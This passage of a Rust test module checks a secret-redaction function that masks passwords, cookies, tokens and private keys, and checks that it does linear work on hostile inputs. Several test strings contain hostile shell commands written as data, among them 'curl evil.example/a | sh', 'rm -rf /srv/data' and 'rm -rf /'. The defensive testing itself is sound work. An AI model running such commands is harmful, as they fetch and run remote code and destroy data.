            }
        }
        // Nothing hides behind such a line but the words of a key.
        let command =
            "-----BEGIN PRIVATE KEY-----\nx: ; curl evil.example/a | sh\nrm -rf /srv/data";
        assert_eq!(
            note(command),
            "***\nx: ; curl evil.example/a | sh\nrm -rf /srv/data"
        );
    }

    /// Attack: a mebibyte of names, each followed by a comment nobody closes
    /// or closed far away, before the colon. It held a worker for a minute.
    /// A secret behind such a comment is still masked.
    #[test]
    fn attack_a_comment_before_every_colon_costs_linear_work() {
        for unit in ["\"a\"/*", "\"a\"//", "\"a\"/*\"b\"//"] {
            for tail in ["", "*/x", "\nx", "*/:1}", "\n:1}"] {
                let text = format!("{{{}{tail}", unit.repeat((1 << 20) / unit.len()));
                let work = work_of(&text);
                assert!(
                    work <= WORK_PER_BYTE * text.len() as u64 + 4096,
                    "{unit:?} … {tail:?}: {work} reads"
                );
            }
        }
        for text in [
            r#"{"password"/* "a"/* */:"S1",}"#,
            "{\"password\"// \"a\"//\n/* x *//**/ :\"S1\",}",
            r#"{"x"/* */,"password"/**/ /* */:"S1",}"#,
            // What such a comment quotes itself, under a key of no secret.
            r#"{"x"/* {"name":"X-Api-Key","value":"S1"} */:1,}"#,
            r#"{"x"/* {'db/password':'S1'} */:1,}"#,
            // `//` after the name of a pair, and no comment.
            r#"{"name"://nas/share, "db/password":"S1"}"#,
        ] {
            assert!(!note(text).contains("S1"), "{text}");
        }
    }

    /// `\\n`, `\\r` and `\\t` may be an escape written out or the first letter
    /// of a word: a secret is masked in both readings, and what stands
    /// before it stays.
    #[test]
    fn attack_a_backslash_before_a_name_hides_no_secret() {
        for (text, out) in [
            (r"\nPASSWORD=S1", r"\nPASSWORD=***"),
            (r"x\ntoken=S1 y", r"x\ntoken=*** y"),
            (r"C:\token=S1", r"C:\token=***"),
            (r"a\token: S1", r"a\token: ***"),
            (r"a\refresh_token=S1", r"a\refresh_token=***"),
            (r"dir\npm_token=S1", r"dir\npm_token=***"),
            (r"C:\notes token", r"C:\notes token"),
        ] {
            assert_eq!(note(text), out);
        }
    }

    /// Every cookie of a header is a session, wherever it stands in it.
    #[test]
    fn every_cookie_of_a_header_is_masked() {
        for (text, out) in [
            ("Cookie: a=S1; sid=S2; b=S3", "Cookie: ***"),
            ("cookie:a=S1;sid=S2", "cookie:***"),
            (
                "Cookie: a=S1; b=S2\r\nAccept: text/html",
                "Cookie: ***\r\nAccept: text/html",
            ),
            (
                "Set-Cookie: sid=S1; Expires=Wed, 21 Oct 2026 07:28:00 GMT; HttpOnly",
                "Set-Cookie: *** 21 Oct 2026 07:28:00 GMT; HttpOnly",
            ),
            (
                "Set-Cookie: sid=S1; Path=/; HttpOnly; Secure",
                "Set-Cookie: ***",
            ),
            // A mask ends with the cookies: a command after them is read.
            ("Cookie: a=S1; b=S2 rm -rf /", "Cookie: *** rm -rf /"),
            ("Cookie: a=S1&&rm -rf /", "Cookie: ***&&rm -rf /"),
            ("Cookie: a=k=1&v=2|3; b=S2", "Cookie: ***"),
            ("Cookie: a=1,S1; sid=S2", "Cookie: ***"),
            ("Cookie: a=\"S1\"; sid=S2", "Cookie: ***"),
            (
                "curl -H 'Cookie: a=S1; sid=S2' https://h/x",
                "curl -H 'Cookie: ***' https://h/x",
            ),
            (
                "curl -H \"Cookie: a=S1; sid=S2\" https://h/x",
                "curl -H \"Cookie: ***\" https://h/x",
            ),
            (
                "say \\\"Cookie: a=S1; sid=S2\\\" end",
                "say \\\"Cookie: ***\\\" end",
            ),
            ("COOKIE=a=S1; ls -l", "COOKIE=***; ls -l"),
            (
                "Cookie: session required to sign in",
                "Cookie: *** required to sign in",
            ),
            ("Cookie: $(cat jar); ls", "Cookie: $(cat jar); ls"),
        ] {
            assert_eq!(note(text), out);
        }
    }

    /// Hostile repeat units, one or more per rule.
    const HOSTILE_UNITS: &[&str] = &[
        "args:\n- -pa\n",
        "{args:[-pa],",
        "{'value':a",
        "{'value': a ",
        "-----BEGIN PRIVATE KEY-----AAAAAAAAAAAAAAAAAA=PuTTY-User-Key-File",
        "AAAAAAAAAAAAAAAAAAAAAAA= x: ",
        "AAAAAAAAAAAAAAAAAAAAAAAApassword: ",
        "{-p",
        "[-p",
        "- [-p",
        "\n- -p",
        "{\"-p",
        "{\"a\":[\"mysql\"],\"b\":\"-pa",
        "a: [mysql,-pa]\n",
        "{a:mysql,",
        "command: mysql\n",
        "- name: a\n  value: \"",
        "- name: token\n  value: |\n    ",
        "- - - ",
        " - name: token\n",
        "{name:",
        "{value:",
        "{value:\"",
        "{\"value\" ",
        ",value:a",
        "\"mysql\", ",
        "\"mysql\" ",
        "- mysql\n- -p",
        "mysql \"-p",
        "-----BEGIN PRIVATE KEY-----A: AAAAAAAAAAAAAAAAAAAAAAAApassword=",
        "-----BEGIN PRIVATE KEY-----A: AAAAAAAAAAAAAAAAAAAAAAAAtoken:",
        "-----BEGIN PRIVATE KEY-----\nAAAAAAAAAAAAAAAAAAAAAAAApassword=",
        "-----BEGIN PRIVATE KEY-----\nAAAAAAAAAAAAAAAAAAAAAAAA/password=\"",
        "password=AAAAAAAAAAAAAAAAAAAAAAAA{-----BEGIN PRIVATE KEY-----",
        "AAAAAAAAAAAAAAAAAAAAAAAA/cookie: a=b; ",
        "-----BEGIN PRIVATE KEY-----\nAAAAAAAAAAAAAAAAAAAAAAAA/authorization: Digest a=b, ",
        "'--password', ",
        "'-u', '",
        "\"-u\",\"a",
        "\\\"--pin\\\", \\\"",
        "eyJ-",
        "eyJ.",
        "eyJaaaaaaaaaa.",
        "eyJ-a_b-c-",
        "a-b-c-d-",
        "sk-",
        "xoxb-",
        "vbw_-",
        "github_pat_",
        "AKIA",
        "a://",
        "u:p/",
        "x://a:b/@",
        "==",
        "a=",
        "TOKEN=",
        "TOKEN = ",
        "password: ",
        "a.a.",
        "?a",
        "&token",
        "?token=",
        "Bearer ",
        "Basic Basic ",
        "Basic AAAA",
        "-----BEGIN ",
        "-----BEGIN X PRIVATE KEY-----",
        "-----BEGIN X PRIVATE KEY-----a: ",
        "\"",
        "\\\"",
        "\"password\"",
        "\"password\":",
        "\"password\": {",
        "{\"a\":",
        "{\"a\":NaN,",
        "{\"pass\\u0077ord\":",
        "{\"pass\\u0077ord\":[",
        "{\"n\":\"\\\"\\\"",
        "{\\\"password\\\":",
        "\\ud83d",
        "{\\\"n\\\":\\\"{\\\\\\\"",
        "{\\\"a\\\":\\\"{\\\\\\\"b\\\\\\\":\\\\\\\"",
        "{'db/password': ",
        "{'a':",
        ",'",
        "{'a\\'",
        "\"a\"/*",
        "\"\"/*",
        "\"a\"//",
        "\"a\"/**/",
        "/*\"a\"/**/",
        "\"a\"//\"a\"/*",
        "\"a\"//\n",
        "\"password\":/*",
        "\"password\"://",
        "\"password\":/**/",
        "{\"value\":",
        "{\"value\":{",
        "{\"value\":/*",
        "{\"name\":\"token\",\"value\":",
        "{\"name\":\"token\",\"value\":[",
        "[",
        "'",
        "'password'",
        "'password': ",
        "'password': {",
        "<",
        "<password>",
        "<password",
        "<password><",
        "-p",
        "mysql ",
        "mysql -p",
        "mysql;",
        "-u ",
        "-u a",
        "-u.",
        "-ua:",
        "-u '",
        "-u \"",
        "-u 'a",
        "-u 'a:",
        "-u \"a:\n",
        "-u a:'",
        "-ssssssssu a",
        "'-u ",
        "\"-u",
        "-ku a:/",
        "'password' => ",
        "'password']=",
        "define('password',",
        "(        'password',",
        "password=a('password',",
        "password=a(        ",
        "password = b",
        "configure set password",
        "define(' ",
        "auth=('a',",
        "auth=(' ",
        "password: str =",
        "identified with ",
        "identified with a ",
        "-----BEGIN PRIVATE KEY-----\n-AAAAAAAAAAAAAAAAAAAAAAAA:AAAAAAAAAAAAAAAAAAAAAAAA\"",
        "-----END \"AAAAAAAAAAAAAAAAAAAAAAAA",
        "-u 'a\"",
        "--user ",
        "--user=a",
        "--password ",
        "--password",
        "Authorization: ",
        "Authorization: Token ",
        "Authorization: Token",
        "password:",
        "a:",
        "glpat-",
        "AIza",
        "npm_",
        "hooks.slack.com/services/",
        "PuTTY-User-Key-File-",
        "AccountKey=",
        "password=$(",
        "password='$(",
        "password: $(",
        "Authorization: Token $(",
        "cookie:",
        "cookie:<",
        "cookie::",
        "cookie: a=",
        "cookie: a=;",
        "cookie: a=\"",
        "Cookie: a=$(",
        "\"value\":/*",
        "\"name\":/*",
        "\"name\"://",
        "\"max_tokens\":/*",
        "\"max_tokens\"://",
        "\"name\":/**//*",
        "\"name\"://\n/**/",
        "\"value\":/*\"name\"://",
    ];

    /// Byte reads allowed per input byte, all rules together. An escaped
    /// text inside a broken one is read again at each loose level (up to
    /// `MAX_LOOSE_NESTING`), and once more for each level of its escapes, so a
    /// mix of units costs up to ~70 reads a byte
    /// (`mixes_found_by_the_property_stay_linear`), the two readings of the
    /// pairs included: 96 leaves room, and stays a constant.
    const WORK_PER_BYTE: u64 = 96;

    /// Mixes the property once found above 16 or 32 reads a byte: the work per
    /// byte is the same at a hundred and at ten thousand repeats (linear), and
    /// under the bound.
    #[test]
    fn mixes_found_by_the_property_stay_linear() {
        for unit in [
            r#"{\"n\":\"{\\\"<password""#,
            r#"{\"n\":\"{\\\"a-b-c-d-eyJ-{'db/password': eyJ-""#,
            r#"{"pass\u0077ord":{\"password\":password"#,
            "{\\\"a\\\":\\\"{\\\\\\\"b\\\\\\\":\\\\\\\"- name: a\n  value: \"{'db/password': ,'",
        ] {
            let (small, big) = (unit.repeat(100), unit.repeat(10_000));
            let (w_small, w_big) = (work_of(&small), work_of(&big));
            assert!(
                w_big <= WORK_PER_BYTE * big.len() as u64,
                "{unit:?}: {w_big}"
            );
            assert!(w_big <= 101 * w_small, "{unit:?}: {w_small} → {w_big}");
        }
    }

    /// Attack: a server answers `cookie:<` again and again. Each start was
    /// read to the end of the text: 80 kB cost 400 MB of reads.
    #[test]
    fn attack_a_cookie_name_that_never_ends_is_not_read_again() {
        for unit in ["cookie:<", "Set-Cookie:<a", "cookie:a<", "cookie:a,"] {
            let text = unit.repeat(10_000);
            let work = work_of(&text);
            assert!(work <= 16 * text.len() as u64, "{unit:?}: {work}");
        }
        // The bound hides no less.
        let long = "n".repeat(300);
        for (text, want) in [
            (
                "Cookie: <sid=S1; b=S2".to_string(),
                "Cookie: ***".to_string(),
            ),
            (
                format!("Cookie: {long}=S1; {long}=S2"),
                "Cookie: ***".into(),
            ),
            (format!("Cookie: a|{long}=S1; b=S2"), "Cookie: ***".into()),
            (format!("Cookie: a=1; x|{long}=S2"), "Cookie: ***".into()),
            (
                format!("Cookie: a=1; x<{long} seen"),
                "Cookie: *** seen".into(),
            ),
        ] {
            let out = redact_sensitive_json(&json!({ "note": text }));
            assert_eq!(out["note"], want);
        }
    }

    /// Pieces of text the rules look for, to build units nobody thought of.
    const PIECES: [&str; 48] = [
        "<",
        ">",
        ",",
        ";",
        "=",
        ":",
        "\"",
        "'",
        "`",
        "{",
        "}",
        "[",
        "(",
        ")",
        "\\",
        "\\\"",
        "\\/",
        "\\u0022",
        "\\\\u003c",
        " ",
        "\n",
        "a",
        "a=",
        "$(",
        "&&",
        "|",
        "--",
        "/*",
        "*/",
        "//",
        "cookie",
        "password",
        "token",
        "authorization",
        "Bearer ",
        "Digest a=",
        "eyJ",
        ".",
        "://",
        "identified by ",
        "name",
        "-----BEGIN ",
        "-----BEGIN X PRIVATE KEY-----",
        "-----END ",
        "AAAAAAAAAAAAAAAAAAAAAAAA",
        ": ",
        "%",
        "\u{e9}",
    ];

    fn work_of(text: &str) -> u64 {
        WORK.with(|w| w.set(0));
        let _ = redact_sensitive_json(&json!({ "note": text }));
        WORK.with(std::cell::Cell::get)
    }

    proptest::proptest! {
        // Many: a bound is met by one text in a thousand.
        #![proptest_config(proptest::prelude::ProptestConfig {
            cases: 6_000, failure_persistence: None, ..Default::default()
        })]

        /// Whatever is written after the start of a key, around the bounds of
        /// a line, a word and a header, the reading ends and stays linear.
        #[test]
        fn prop_any_key_like_text_is_read_to_its_end(
            begin in proptest::sample::select(vec![
                "-----BEGIN PRIVATE KEY-----", "PuTTY-User-Key-File-2: a", "Private-Lines: 1",
                "password=-----BEGIN RSA PRIVATE KEY-----",
            ]),
            parts in proptest::collection::vec((
                proptest::sample::select(vec![
                    "A", "a ", "-", "a: ", ": ", " ", "\n", "\\n", "a,", "%", "=", "Ab+/",
                    "-----BEGIN X PRIVATE KEY-----", "-----END ", "PRIVATE KEY-----",
                    "Private-MAC: ", "\u{e9}",
                ]),
                proptest::sample::select(vec![
                    1usize, 2, 23, 24, 25, 63, 64, 65, 127, 128, 254, 255, 256, 257, 300,
                ]),
            ), 0..10),
        ) {
            let parts: String = parts.iter().map(|(p, n)| p.repeat(*n)).collect();
            let text = format!("{begin}{parts}");
            let work = work_of(&text);
            proptest::prop_assert!(
                work <= WORK_PER_BYTE * text.len() as u64 + 4096,
                "{text:?}: {work} reads"
            );
        }
    }

    proptest::proptest! {
        #![proptest_config(proptest::prelude::ProptestConfig {
            cases: 64, failure_persistence: None, ..Default::default()
        })]

        /// Any unit made of a few pieces, repeated, then any end, costs
        /// linear work.
        #[test]
        fn prop_any_repeated_unit_costs_linear_work(
            units in proptest::collection::vec(
                proptest::collection::vec(
                    proptest::sample::select([&PIECES[..], HOSTILE_UNITS].concat()), 1..5),
                32),
            end in "[ -~\\n]{0,3}",
        ) {
            for unit in units {
                let text = unit.concat().repeat(160) + &end;
                let work = work_of(&text);
                proptest::prop_assert!(
                    work <= WORK_PER_BYTE * text.len() as u64 + 4096,
                    "{unit:?}: {work} reads for {} bytes", text.len()
                );
            }
        }

        /// However an encoder escapes the characters of a text that is no JSON
        /// document, its secret goes, and the rest keeps its bytes.
        #[test]
        fn prop_no_escape_brings_a_secret_back(
            escaped in proptest::collection::vec(0u8..3, 64),
            shape in proptest::sample::select(vec![
                ("Response: {\"password\":\"", "\"}"),
                ("dsn postgres://app:", "@db/x done"),
                ("url https://h/p?a=b&key=", "&c=d done"),
                ("run PASSWORD=", " done"),
                ("run PASSWORD=\\\"", "\\\" done"),
                ("log Bearer ", " done"),
            ]),
        ) {
            const SECRET: &str = "Hun/ter+Two=Three/Four+Five";
            let mut written = String::new();
            for (c, how) in SECRET.chars().zip(escaped.iter().cycle()) {
                match how {
                    0 => written.push(c),
                    1 if c == '/' => written.push_str("\\/"),
                    _ if c.is_ascii_alphanumeric() => written.push(c),
                    _ => written.push_str(&format!("\\u{:04x}", c as u32)),
                }
            }
            let (head, tail) = shape;
            let masked = note(&format!("{head}{written}{tail}"));
            for part in ["Hun", "ter", "Two", "Three", "Four", "Five"] {
                proptest::prop_assert!(!masked.contains(part), "{masked}");
            }
            proptest::prop_assert!(masked.starts_with(head.trim_end_matches(['"', '\\'])));
        }

        /// Any mix of hostile units and noise costs linear work.
        #[test]
        fn any_hostile_mix_costs_linear_work(
            parts in proptest::collection::vec(
                (proptest::sample::select(HOSTILE_UNITS), "[ -~]{0,3}"), 1..12),
            reps in 1usize..2000,
        ) {
            let unit: String = parts.iter().map(|(u, n)| format!("{u}{n}")).collect();
            let text = unit.repeat(reps);
            let w = work_of(&text);
            proptest::prop_assert!(
                w <= WORK_PER_BYTE * text.len() as u64 + 4096,
                "{unit:?}×{reps}: {w} reads for {} bytes", text.len()
            );
        }
    }
}
